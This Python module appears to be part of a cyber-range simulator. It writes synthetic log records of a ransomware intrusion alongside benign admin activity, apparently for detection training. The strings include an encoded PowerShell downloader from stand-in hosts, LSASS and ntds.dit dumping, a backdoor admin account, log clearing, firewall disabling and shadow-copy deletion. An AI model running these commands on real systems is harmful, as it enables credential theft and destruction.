"""Attacker moves (and look-alike harmless work). These only write log records; nothing here runs anything."""
import base64
from engine import Sim, Pid, SYS, S32, PS, OFFICE, CHROME, TICK, CUT, leaf, stamp

EXPL, SVCH, SERVC, CMD = "C:\\Windows\\explorer.exe", S32 + "svchost.exe", S32 + "services.exe", S32 + "cmd.exe"
WMIP = S32 + "wbem\\WmiPrvSE.exe"
ADMIN = "CORP\\Administrator"


def b64(s):
    return base64.b64encode(s.encode("utf-16-le")).decode()


class Range(Sim):
    # ---- names that hide among the vendor software already on the hosts --------------------------
    def endpoint(self, named=True):
        r = self.r
        ip = r.choice(["203.0.113.%d", "198.51.100.%d", "192.0.2.%d", "45.77.%d." % r.randint(10, 220) + "%d",
                       "104.238.%d." % r.randint(120, 190) + "%d", "34.%d." % r.randint(70, 140) + "%d.18"]) % r.randint(20, 240)
        a = ["sync", "static", "telemetry", "edge", "cdn", "assets", "push", "metrics", "update", "api", "content"]
        b = ["global", "prod", "live", "hub", "cache", "relay", "node", "stream"]
        name = r.choice(["%s-%s%d" % (r.choice(a), r.choice(b), r.randint(2, 99)), "%s%s" % (r.choice(b), r.choice(a)),
                         "%s%d.%s-%s" % (r.choice(a), r.randint(1, 9), r.choice(b), r.choice(a))])
        name += r.choice([".com", ".net", ".io", ".app", ".cloud", ".services", ".co"])
        return (name if named else None, ip)

    def implant_path(self, user):
        u = "C:\\Users\\%s\\AppData\\" % user.split("\\")[-1]
        return self.pick(u + "Local\\Microsoft\\OneDrive\\OneDriveSyncHelper.exe", u + "Roaming\\Zoom\\bin\\ZoomOpener.exe",
                         "C:\\ProgramData\\Adobe\\ARM\\AdobeARMSvc.exe", "C:\\ProgramData\\Intel\\DSA\\DSATray.exe",
                         u + "Local\\SlackUpdate\\slackupd.exe", "C:\\ProgramData\\Dropbox\\Update\\DbxSvcHost.exe",
                         u + "Local\\Temp\\%s.exe" % self.word(7), "C:\\Users\\Public\\Libraries\\RtkAudHelper.exe")

    def task_name(self):
        r = self.r
        return "\\%s\\%s%s%s" % (r.choice(["Microsoft", "IT", "Desktop", "ServiceDesk", "DataOps"]),
                                r.choice(["Contoso", "Wingtip", "Alpine", "Fourth", "Nightly", "Rolling", "Proseware"]),
                                r.choice(["Inventory", "Cache", "Licensing", "Telemetry", "Collector", "Hygiene"]),
                                r.choice(["Agent", "Monitor", "Helper", "Sync", "Maintenance"]))

    def user_of(self, hid):
        return "CORP\\" + self.host[hid]["user"]

    # ---- initial access ------------------------------------------------------------------------
    def fetch(self, hid, image, user, pid, ep, size):
        """A stage pulled from the attacker's server, with the traces a real download leaves."""
        name, ip = ep
        t = self.few(1, 4)
        if name:
            self.dns(hid, image, user, pid, name, ip, t=t)
        self.net(hid, image, user, pid, ip, 443, t=t + 1)
        took = self.r.uniform(.6, 6)
        self.conn(self.ip(hid), ip, 443, self.r.randint(700, 2600), size, took, t=t + 1)
        self.t = t + 1 + took                                                # the file can only be saved once it has arrived
        self.fw(hid, ip, rule="allow-web" if name else "default-allow", t=t + 1)

    def phish(self, hid, how, ep):
        user, lid, u = self.user_of(hid), self.lid(), self.host[hid]["user"]
        temp = "C:\\Users\\%s\\AppData\\Local\\Temp\\" % u
        doc = self.pick("Invoice_%d" % self.r.randint(1000, 9999), "Payroll_Nov_%d" % self.r.randint(1, 30),
                        "Contract_Review_%d" % self.r.randint(10, 99), "Shipment_%d" % self.r.randint(10000, 99999))
        image = self.implant_path(user)
        self.set("initial access", "T1566.001", "Malicious attachment opened by %s" % user)
        if how == "word":
            app = OFFICE + "WINWORD.EXE"
            self.file(hid, OFFICE + "OUTLOOK.EXE", "C:\\Users\\%s\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\%s\\%s.docm" % (u, self.word(8).upper(), doc), user, Pid())
            self.few(8, 50)
            p0 = self.proc(hid, OFFICE + "OUTLOOK.EXE", app, '"%s" /n "%s.docm"' % (app, doc), user, lid)
            self.few(5, 35)
            self.set("execution", "T1059.001", "Word starts a hidden PowerShell downloader")
            p1 = self.proc(hid, app, PS, "powershell -NoLogo -NoProfile -w hidden -enc " + b64(
                "$c=New-Object Net.WebClient;$c.DownloadFile('https://%s/%s','%s')" % (ep[0] or ep[1], self.word(6), image)), user, lid, p0)
            self.fetch(hid, PS, user, p1, ep, self.r.randint(180000, 900000))
            self.few(1, 6)
            self.file(hid, PS, image, user, p1)
            self.few(1, 9)
            pid = self.proc(hid, PS, image, '"%s"' % image, user, lid, p1, own=True)
        elif how == "excel":
            app = OFFICE + "EXCEL.EXE"
            p0 = self.proc(hid, EXPL, app, '"%s" "C:\\Users\\%s\\Downloads\\%s.xlsm"' % (app, u, doc), user, lid)
            self.few(6, 40)
            self.set("execution", "T1218.010", "Excel registers a DLL dropped in Temp; the DLL carries the implant")
            dll = temp + self.pick("xlhelper64.dll", "spellck2.dll", "xlsview.dll")
            self.file(hid, app, dll, user, p0)
            self.few(1, 5)
            image = S32 + "regsvr32.exe"
            cmdl = "regsvr32.exe /s %s" % dll
            pid = self.proc(hid, app, image, cmdl, user, lid, p0)
            f = self.foothold(hid, user, lid, image, pid, cmdl)
            f.payload = dll
            return f
        elif how == "hta":
            app = OFFICE + "OUTLOOK.EXE"
            hta = "C:\\Users\\%s\\AppData\\Local\\Microsoft\\Windows\\INetCache\\%s.hta" % (u, doc)
            p1 = self.proc(hid, app, S32 + "mshta.exe", "mshta.exe %s" % hta, user, lid)
            self.set("execution", "T1218.005", "mshta runs the attachment and pulls a DLL")
            self.fetch(hid, S32 + "mshta.exe", user, p1, ep, self.r.randint(90000, 400000))
            dll = "C:\\Users\\%s\\AppData\\Roaming\\Microsoft\\Excel\\%s.dll" % (u, self.word(6))
            self.few(1, 5)
            self.file(hid, S32 + "mshta.exe", dll, user, p1)
            self.few(1, 5)
            image, cmdl = S32 + "rundll32.exe", "rundll32.exe %s,DllRegisterServer" % dll
            pid = self.proc(hid, S32 + "mshta.exe", image, cmdl, user, lid, p1)
            f = self.foothold(hid, user, lid, image, pid, cmdl)
            f.payload = dll
            return f
        else:                                                               # drive-by download
            self.stage = ("initial access", "T1189", "Fake update downloaded in Chrome and run by %s" % user)
            js = "C:\\Users\\%s\\Downloads\\%s.js" % (u, self.pick("Update_130.0.6723", "Teams_Setup_x64", "invoice_viewer"))
            self.file(hid, CHROME, js, user, Pid())
            self.few(10, 60)
            p1 = self.proc(hid, EXPL, S32 + "wscript.exe", 'wscript.exe "%s"' % js, user, lid)
            self.set("execution", "T1059.007", "The script pulls and starts the implant")
            self.fetch(hid, S32 + "wscript.exe", user, p1, ep, self.r.randint(180000, 900000))
            self.few(1, 6)
            self.file(hid, S32 + "wscript.exe", image, user, p1)
            self.few(1, 9)
            pid = self.proc(hid, S32 + "wscript.exe", image, '"%s"' % image, user, lid, p1, own=True)
        f = self.foothold(hid, user, lid, image, pid, '"%s"' % image)
        f.payload = image
        return f

    # ---- command and control ---------------------------------------------------------------------
    def c2(self, f, eps, style, every=(1, 3), start=None, stop=None, chat=1):
        """Beacons from a foothold until `stop`. every = gap between beacons in ticks, drawn each time."""
        eps = eps if isinstance(eps, list) else [eps]
        for name, ip in eps:
            for v, kind in ((name, "domain"), (ip, "ip")):
                if v and v not in [c["value"] for c in self.facts["c2"]] and not (kind == "ip" and style == "shared-ip"):
                    self.facts["c2"].append(dict(value=v, kind=kind, from_host=f.hid, style=style, since=stamp(self.t)))
        f.remote = eps[0][1]
        keep, self.stage = self.stage, ("command and control", {"dns": "T1071.004"}.get(style, "T1071.001"),
                                        "Beacon from %s (%s)" % (self.hn(f.hid), style))
        r, t = self.r, (self.t if start is None else start) + r_uniform(self.r, 3, 70)
        end = CUT if stop is None else stop
        size = (512, 148)
        while t < end:
            self.cluster += 1
            name, ip = eps[0] if len(eps) == 1 or r.random() < .75 else r.choice(eps[1:])
            for _ in range(r.randint(1, chat)):
                if style in ("web", "shared-ip"):                            # looks like browsing
                    self.dns(f.hid, f.image, f.user, f.pid, name, ip, t=t)
                    self.http(f.hid, ip, name, uri=r.choice(["/", "/", "/api/v1/sync", "/static/app.js"]), t=t)
                    self.fw(f.hid, ip, t=t)
                elif style == "ip":                                          # bare address, process visible
                    if r.random() < .6:
                        self.net(f.hid, f.image, f.user, f.pid, ip, 443, t=t)
                    self.conn(self.ip(f.hid), ip, 443, *size, r.uniform(.1, .7), t=t)
                    if r.random() < .5:
                        self.fw(f.hid, ip, rule="default-allow", t=t)
                elif style == "quiet":                                       # network trace only, sized like the noise
                    self.conn(self.ip(f.hid), ip, 443, *size, r.uniform(.1, .7), t=t)
                    if r.random() < .2:
                        self.fw(f.hid, ip, rule="default-allow", t=t)
                elif style == "dns":                                         # data carried in lookups
                    label = "".join(r.choice("abcdefghijklmnopqrstuvwxyz234567") for _ in range(r.randint(28, 52)))
                    self.dns(f.hid, f.image, f.user, f.pid, "%s.%s" % (label, name), ip, t=t, qtype=r.choice(["TXT", "TXT", "A"]))
                t += r.uniform(1, 35)
            t += TICK * r.uniform(*every)
        self.stage = keep

    def close(self, *fs):
        """Final host state for the footholds."""
        for f in fs:
            self.running(f.hid, f.image, f.user, f.cmd, f.pid, getattr(f, "remote", None))

    # ---- persistence ---------------------------------------------------------------------------
    def persist(self, f, how):
        cmdl = f.cmd.replace('"', "") if leaf(f.image) not in ("regsvr32.exe", "rundll32.exe") else f.cmd
        if how == "run":
            name = leaf(f.payload).rsplit(".", 1)[0] if self.r.random() < .7 else self.pick("SecurityHealthTray", "OneDriveSetup", "TeamsMachineUpdate")
            self.set("persistence", "T1547.001", "Run key %s on %s" % (name, self.hn(f.hid)))
            self.proc(f.hid, f.image, S32 + "reg.exe", "reg.exe add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v %s /t REG_SZ /d \"%s\" /f" % (name, cmdl), f.user, f.lid, f.pid)
            self.artifact(f.hid, "autoruns", name, f.payload, cmdl)
        elif how == "task":
            name = self.task_name()
            self.set("persistence", "T1053.005", "Scheduled task %s on %s" % (name, self.hn(f.hid)))
            self.proc(f.hid, f.image, S32 + "schtasks.exe", "schtasks.exe /create /tn \"%s\" /tr \"%s\" /sc minute /mo %d /f" % (name, cmdl, self.pick(15, 20, 30, 60)), f.user, f.lid, f.pid)
            self.few(0, 3)
            self.task(f.hid, name, cmdl, self.pick(f.user, "LocalSystem") if f.user != SYS else "LocalSystem")
            self.artifact(f.hid, "scheduled_tasks", name, f.payload, cmdl)
        else:
            name = self.pick("IntelDSAHelper", "AdobeARMSvc", "gupdatem2", "WinTelemetrySvc", "DbxMaint")
            self.set("persistence", "T1543.003", "Auto-start service %s on %s" % (name, self.hn(f.hid)))
            self.proc(f.hid, f.image, S32 + "sc.exe", "sc.exe create %s binPath= \"%s\" start= auto" % (name, cmdl), f.user, f.lid, f.pid)
            self.few(0, 3)
            self.service(f.hid, name, cmdl, "LocalSystem" if f.user == SYS else f.user, "auto start")
            self.artifact(f.hid, "services", name, f.payload, cmdl)

    # ---- discovery -----------------------------------------------------------------------------
    def look(self, f, n, shell=True):
        self.set("discovery", "T1087/T1018/T1482", "Reconnaissance commands on %s" % self.hn(f.hid))
        pool = [("whoami.exe", "whoami /all"), ("net.exe", "net user /domain"), ("net.exe", 'net group "Domain Admins" /domain'),
                ("nltest.exe", "nltest /dclist:corp.local"), ("nltest.exe", "nltest /domain_trusts"),
                ("ipconfig.exe", "ipconfig /all"), ("systeminfo.exe", "systeminfo"), ("net.exe", "net view /domain:corp"),
                ("net.exe", "net view \\\\%s" % self.hn(self.r.choice(["SRV-FILE", "SRV-SQL", "SRV-MGMT"]))),
                ("tasklist.exe", "tasklist /svc"), ("quser.exe", "quser /server:%s" % self.hn("SRV-MGMT")),
                ("arp.exe", "arp -a"), ("net.exe", "net localgroup administrators")]
        parent, ppid = f.image, f.pid
        if shell:
            ppid = self.proc(f.hid, f.image, CMD, self.pick("cmd.exe", "cmd.exe /Q", "C:\\Windows\\System32\\cmd.exe"), f.user, f.lid, f.pid)
            parent = CMD
        for exe, cmdl in self.r.sample(pool, n):
            self.few(4, 75)
            p = self.proc(f.hid, parent, S32 + exe, cmdl, f.user, f.lid, ppid)
            if "/domain" in cmdl or "dclist" in cmdl:
                self.few(0, 2)
                self.ticket(f.user if f.user != SYS else "CORP\\%s$" % self.hn(f.hid), "LDAP/DC01", self.ip(f.hid))

    def sweep(self, f, targets):
        self.set("discovery", "T1135", "Shares checked on several servers from %s" % self.hn(f.hid))
        for h in targets:
            self.few(1, 12)
            self.net(f.hid, f.image, f.user, f.pid, self.ip(h), 445)
            self.conn(self.ip(f.hid), self.ip(h), 445, self.r.randint(300, 1600), self.r.randint(200, 2800), self.r.uniform(.05, .8))

    # ---- credentials ---------------------------------------------------------------------------
    def dump(self, f, how, accounts):
        self.set("credential access", {"sam": "T1003.002", "ntds": "T1003.003"}.get(how, "T1003.001"),
                 "Passwords taken from %s: %s" % (self.hn(f.hid), ", ".join(a for a, _ in accounts)))
        if how == "comsvcs":
            path = self.pick("C:\\Windows\\Temp\\%s.dmp" % self.word(5), "C:\\ProgramData\\Microsoft\\Windows\\WER\\Temp\\lsass.dmp")
            p = self.proc(f.hid, f.image, S32 + "rundll32.exe", "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump %d %s full" % (self.r.randrange(620, 960, 4), path), f.user, f.lid, f.pid)
            self.few(0, 2)
            self.lsass(f.hid, S32 + "rundll32.exe", "0x1438", f.user, p)
            self.few(0, 3)
            self.file(f.hid, S32 + "rundll32.exe", path, f.user, p)
        elif how == "tool":
            img = self.pick("C:\\ProgramData\\Intel\\DSA\\dsadiag.exe", "C:\\Windows\\Temp\\%s.exe" % self.word(6))
            self.file(f.hid, f.image, img, f.user, f.pid)
            self.few(2, 20)
            p = self.proc(f.hid, f.image, img, "%s -accepteula -ma lsass.exe C:\\Windows\\Temp\\lsass.dmp" % leaf(img), f.user, f.lid, f.pid, own=True)
            self.few(0, 2)
            self.lsass(f.hid, img, "0x1fffff", f.user, p)
            self.few(0, 3)
            self.file(f.hid, img, "C:\\Windows\\Temp\\lsass.dmp", f.user, p)
        elif how == "memory":                                                # no file, only the handle
            self.lsass(f.hid, f.image, self.pick("0x1010", "0x1410", "0x1438"), f.user, f.pid)
        elif how == "sam":
            for hive in ("sam", "system"):
                p = self.proc(f.hid, f.image, S32 + "reg.exe", "reg.exe save HKLM\\%s C:\\ProgramData\\%s.tmp /y" % (hive.upper(), self.word(4)), f.user, f.lid, f.pid)
                self.few(1, 8)
        elif how == "ntds":
            d = self.word(5)
            p = self.proc(f.hid, f.image, S32 + "ntdsutil.exe", 'ntdsutil "ac i ntds" "ifm" "create full C:\\Windows\\Temp\\%s" q q' % d, f.user, f.lid, f.pid)
            self.few(3, 30)
            self.file(f.hid, S32 + "ntdsutil.exe", "C:\\Windows\\Temp\\%s\\Active Directory\\ntds.dit" % d, f.user, p)
        for a, tier in accounts:
            self.stolen(a, tier, f.hid)

    def roast(self, f, weak=True):
        self.set("credential access", "T1558.003", "Service tickets requested in a burst from %s" % self.hn(f.hid))
        for s in self.r.sample(["MSSQLSvc/SRV-FILE01:1433", "MSSQLSvc/SRV-SQL01:1433", "HTTP/intranet", "cifs/SRV-FILE01",
                                "HTTP/SRV-MGMT01", "host/SRV-PRINT01", "CIFS/SRV-WEB01"], 5):
            self.few(0, 4)
            self.ticket(f.user, s, self.ip(f.hid), "0x17" if weak else "0x12")

    # ---- lateral movement ------------------------------------------------------------------------
    def move(self, f, dst, account, how, image=None, own=True):
        """From foothold f to host dst with a stolen account. Returns the new foothold."""
        server = not dst.startswith("WKS")
        src, there, lid = self.ip(f.hid), self.ip(dst), self.lid()
        image = image or self.pick("C:\\Windows\\Temp\\%s.exe" % self.word(7), "C:\\ProgramData\\Adobe\\ARM\\AdobeARMSvc.exe",
                                   "C:\\ProgramData\\Intel\\DSA\\DSATray.exe", "C:\\Windows\\%s.exe" % self.word(8))
        tech = dict(service="T1021.002/T1569.002", wmi="T1047", winrm="T1021.006", task="T1053.005/T1021.002", rdp="T1021.001")[how]
        self.set("lateral movement", tech, "%s to %s as %s (%s)" % (self.hn(f.hid), self.hn(dst), account, how))
        if how != "rdp":                                                     # copy the implant over the admin share
            kernel = Pid(); kernel.value = 4                                 # admin-share traffic belongs to the System process
            self.net(f.hid, "System", SYS, kernel, there, 445)
            self.conn(src, there, 445, self.r.randint(180000, 900000), self.r.randint(900, 4200), self.r.uniform(.8, 5))
            self.few(0, 2)
            self.logon(dst, account, 3, src, lid if server else (lid if self.r.random() < .5 else None))
            if server:
                self.few(0, 2)
                self.priv(dst, account, lid)
            self.few(0, 3)
            self.file(dst, S32 + "svchost.exe", image, SYS, Pid())
            self.few(3, 25)
        user, cmdl = SYS, image
        if how == "service":
            name = self.pick("PSEXESVC", self.word(8), "RemoteDiagSvc", "WinTelemetrySvc")
            self.conn(src, there, 445, 4200, 980, 2.1)
            self.service(dst, name, image, account)
            self.few(0, 2)
            pid = self.proc(dst, SERVC, image, image, SYS, lid, own=own)
        elif how == "wmi":
            self.proc(f.hid, f.image, S32 + "wbem\\WMIC.exe", "wmic /node:%s process call create \"%s\"" % (self.hn(dst), image), f.user, f.lid, f.pid)
            self.few(0, 2)
            self.conn(src, there, 135, self.r.randint(900, 2600), self.r.randint(500, 1500), self.r.uniform(.05, .5), "dce_rpc")
            user = account
            pid = self.proc(dst, WMIP, image, image, user, lid, own=own)
        elif how == "winrm":
            self.conn(src, there, 5985, self.r.randint(3000, 9000), self.r.randint(1500, 7000), self.r.uniform(1, 9), "http")
            user = account
            p = self.proc(dst, SVCH, S32 + "wsmprovhost.exe", "wsmprovhost.exe -Embedding", user, lid)
            self.few(1, 6)
            pid = self.proc(dst, S32 + "wsmprovhost.exe", image, image, user, lid, p, own=own)
        elif how == "task":
            name = self.task_name()
            self.proc(f.hid, f.image, S32 + "schtasks.exe", "schtasks.exe /create /s %s /tn \"%s\" /tr %s /sc once /st 00:00 /ru SYSTEM /f" % (self.hn(dst), name, image), f.user, f.lid, f.pid)
            self.few(0, 3)
            self.task(dst, name, image, account)
            self.artifact(dst, "scheduled_tasks", name, image, image)
            self.few(1, 12)
            pid = self.proc(dst, SVCH, image, image, SYS, lid, own=own)
        else:
            self.conn(src, there, 3389, self.r.randint(40000, 300000), self.r.randint(400000, 4000000), self.r.uniform(120, 900), "rdp")
            self.few(1, 3)
            self.logon(dst, account, 10, src, lid)
            self.emit("security", 4778, host=self.hn(dst), account_name=account, client_address=src, session_name="RDP-Tcp")
            if server:
                self.priv(dst, account, lid)
            self.few(20, 80)
            user, image, cmdl = account, PS, '"%s"' % PS
            pid = self.proc(dst, EXPL, PS, cmdl, user, lid)
        g = self.foothold(dst, user, lid, image, pid, cmdl)
        g.payload = image
        return g

    def failed_move(self, f, dst, why="445"):
        self.set("lateral movement", "T1021.002", "Attempt on %s that did not work" % self.hn(dst))
        for _ in range(self.r.randint(1, 3)):
            self.net(f.hid, f.image, f.user, f.pid, self.ip(dst), 445)
            self.conn(self.ip(f.hid), self.ip(dst), 445, self.r.randint(180, 700), self.r.randint(100, 500), self.r.uniform(.02, .4))
            self.few(4, 60)

    # ---- backdoor, staging, impact ---------------------------------------------------------------
    def backdoor(self, f, name, domain=True):
        self.set("persistence", "T1136", "Backdoor account %s created" % name)
        flag = " /domain" if domain else ""
        self.proc(f.hid, f.image, S32 + "net.exe", "net user %s %s /add%s" % (name, self.word(5).title() + "!%d" % self.r.randint(100, 999), flag), f.user, f.lid, f.pid)
        self.few(3, 30)
        self.proc(f.hid, f.image, S32 + "net.exe", ('net group "Domain Admins" %s /add /domain' if domain else "net localgroup administrators %s /add") % name, f.user, f.lid, f.pid)
        self.facts["backdoor_accounts"].append(dict(account="CORP\\" + name if domain else name, host=f.hid, time=stamp(self.t)))
        self.details[f.hid]["local_users"].append({"username": name, "is_admin": True, "enabled": True, "last_logon": "-"})

    def steal(self, f, ep):
        self.set("exfiltration", "T1560/T1041", "Files packed on %s and sent out" % self.hn(f.hid))
        z = "C:\\ProgramData\\%s.zip" % self.word(6)
        p = self.proc(f.hid, f.image, PS, "powershell -NoLogo -NoProfile -Command \"Compress-Archive -Path '%s' -DestinationPath '%s'\"" % ("D:\\Shares\\Finance\\*" if f.hid == "SRV-FILE" else "\\\\SRV-FILE01\\Finance\\*", z), f.user, f.lid, f.pid)
        if f.hid != "SRV-FILE":
            self.conn(self.ip(f.hid), self.ip("SRV-FILE"), 445, 41000, self.r.randint(30000000, 90000000), self.r.uniform(40, 200))
        self.few(60, 200)
        self.file(f.hid, PS, z, f.user, p)
        for _ in range(self.r.randint(3, 6)):
            self.few(8, 90)
            self.conn(self.ip(f.hid), ep[1], 443, self.r.randint(4000000, 16000000), self.r.randint(3000, 9000), self.r.uniform(8, 70))
            self.fw(f.hid, ep[1])

    def cover(self, f):
        self.set("defense evasion", "T1562.001/T1070.001", "Protection weakened on %s" % self.hn(f.hid))
        for exe, c in self.r.sample([(PS, "powershell -NoLogo -NoProfile -Command \"Add-MpPreference -ExclusionPath C:\\ProgramData\""),
                                     (S32 + "wevtutil.exe", "wevtutil cl Security"),
                                     (S32 + "netsh.exe", "netsh advfirewall set allprofiles state off")], 2):
            self.few(4, 60)
            self.proc(f.hid, f.image, exe, c, f.user, f.lid, f.pid)

    def ransom(self, f, how, order, per_tick=(1, 3), stop=None):
        """Roll the encryptor out from foothold f. how = gpo or psexec."""
        exe = self.pick("C:\\Windows\\Temp\\%s.exe" % self.word(6), "C:\\ProgramData\\winupd.exe")
        ext = "." + self.word(5)
        if how == "gpo":
            self.set("impact", "T1484.001", "Ransomware pushed to the whole domain through a new group policy")
            pol = "C:\\Windows\\SYSVOL\\domain\\Policies\\{%s}\\Machine\\" % self.guid()
            p = self.proc(f.hid, f.image, PS, "powershell -NoLogo -NoProfile -Command \"New-GPO -Name 'Workstation Update Policy' | New-GPLink -Target 'DC=corp,DC=local'\"", f.user, f.lid, f.pid)
            self.few(5, 40)
            self.file(f.hid, PS, pol + "Preferences\\ScheduledTasks\\ScheduledTasks.xml", f.user, p)
            self.few(2, 20)
            self.file(f.hid, f.image, "C:\\Windows\\SYSVOL\\domain\\scripts\\" + leaf(exe), f.user, f.pid)
            self.wait(1, 3)
        queue = [h for h in order]
        while queue and self.t < (stop or CUT) - TICK:
            for hid in [queue.pop(0) for _ in range(min(len(queue), self.r.randint(*per_tick)))]:
                self.few(2, 30)
                self.set("impact", "T1486", "Files encrypted on %s" % self.hn(hid))
                if how == "psexec":
                    self.conn(self.ip(f.hid), self.ip(hid), 445, self.r.randint(200000, 700000), 980, self.r.uniform(1, 4))
                    self.logon(hid, ADMIN, 3, self.ip(f.hid))
                    self.service(hid, self.word(8), exe, ADMIN)
                else:
                    self.task(hid, "\\Workstation Update Policy", exe, "LocalSystem")
                p = self.proc(hid, SVCH if how == "gpo" else SERVC, exe, exe, SYS, None, own=True)
                self.few(0, 5)
                self.proc(hid, exe, S32 + "vssadmin.exe", "vssadmin.exe delete shadows /all /quiet", SYS, None, p)
                u = self.host[hid]["user"]
                for _ in range(self.r.randint(3, 6)):
                    self.few(0, 4)
                    self.file(hid, exe, "C:\\Users\\%s\\Documents\\%s_%d.%s%s" % (u, self.pick("Report", "Budget", "Review", "Notes", "Plan"), self.r.randint(1, 99), self.pick("docx", "xlsx"), ext), SYS, p)
                self.file(hid, exe, "C:\\Users\\Public\\Desktop\\RESTORE_FILES.txt", SYS, p)
                self.host[hid]["encrypted"] = True
                self.facts["encrypted_hosts"].append(dict(host=hid, hostname=self.hn(hid), time=stamp(self.t)))
            self.t = (int(self.t) // TICK + 1) * TICK + self.r.uniform(2, 75)

    def guid(self):
        h = "%032X" % self.r.getrandbits(128)
        return "-".join((h[:8], h[8:12], h[12:16], h[16:20], h[20:]))

    # ---- harmless work that looks suspicious -------------------------------------------------------
    def helpdesk(self, hid):
        """An IT person troubleshooting their own computer."""
        user, lid = self.user_of(hid), self.lid()
        self.set("harmless", "", "IT person troubleshooting the network on %s" % self.hn(hid))
        p = self.proc(hid, EXPL, CMD, '"%s"' % CMD, user, lid)
        for exe, c in self.r.sample([("ipconfig.exe", "ipconfig /all"), ("nltest.exe", "nltest /dsgetdc:corp.local"),
                                     ("whoami.exe", "whoami"), ("gpupdate.exe", "gpupdate /force"), ("ipconfig.exe", "ipconfig /flushdns"),
                                     ("net.exe", "net use"), ("systeminfo.exe", "systeminfo"), ("PING.EXE", "ping %s" % self.hn("DC01"))], 5):
            self.few(6, 90)
            self.proc(hid, CMD, S32 + exe, c, user, lid, p)

    def rollout(self, src, targets):
        """Admin installs a support agent on many computers; every copy talks to the vendor."""
        name, ip = "agent.lakeside-support.com", "34.117.88.%d" % self.r.randint(10, 200)
        exe = "C:\\Program Files\\Lakeside Support\\LsAgent.exe"
        t0, hosts = self.t, []
        for h in targets:
            self.t += self.r.uniform(40, 260)
            self.set("harmless", "", "Administrator installs a support agent on %s" % self.hn(h))
            self.conn(self.ip(src), self.ip(h), 445, self.r.randint(900000, 940000), 980, self.r.uniform(1, 4))
            self.logon(h, ADMIN, 3, self.ip(src))
            self.service(h, "PSEXESVC", "C:\\Windows\\PSEXESVC.exe", ADMIN)
            p = self.proc(h, "C:\\Windows\\PSEXESVC.exe", S32 + "msiexec.exe", "msiexec.exe /i \\\\SRV-MGMT01\\pkg$\\LakesideAgent.msi /qn", SYS, None)
            self.few(5, 40)
            self.service(h, "LakesideAgent", exe, "LocalSystem", "auto start")
            self.artifact(h, "services", "LakesideAgent", exe, exe, bad=False)
            q = self.proc(h, SERVC, exe, '"%s"' % exe, SYS, None)
            self.running(h, exe, SYS, '"%s"' % exe, q, ip)
            hosts.append((h, q, self.t))
        for h, q, t in hosts:
            self.stage = ("harmless", "", "Support agent on %s talks to its vendor" % self.hn(h))
            t += self.r.uniform(5, 60)
            while t < CUT:
                self.cluster += 1
                self.dns(h, exe, SYS, q, name, ip, t=t)
                self.conn(self.ip(h), ip, 443, self.r.randint(500, 1500), self.r.randint(150, 900), self.r.uniform(.1, .7), t=t)
                self.fw(h, ip, t=t)
                t += self.r.uniform(8, 16) * TICK
        self.t = max(self.t, t0)

    def admin_tour(self, src):
        """Administrator hops between servers by RDP, reads settings, and collects a crash dump."""
        for s in self.r.sample(["SRV-FILE", "SRV-SQL", "SRV-PRINT", "SRV-WEB", "SRV-MGMT"], 4):
            lid = self.lid()
            self.set("harmless", "", "Administrator maintenance on %s" % self.hn(s))
            self.logon(s, ADMIN, 10, self.ip(src), lid)
            self.emit("security", 4778, host=self.hn(s), account_name=ADMIN, client_address=self.ip(src), session_name="RDP-Tcp")
            self.priv(s, ADMIN, lid)
            self.few(20, 90)
            p = self.proc(s, EXPL, PS, '"%s"' % PS, ADMIN, lid)
            self.few(10, 60)
            self.proc(s, PS, S32 + "sc.exe", "sc.exe query type= service", ADMIN, lid, p)
            self.few(20, 200)
            self.wait(2, 8)


def r_uniform(r, a, b):
    return r.uniform(a, b)
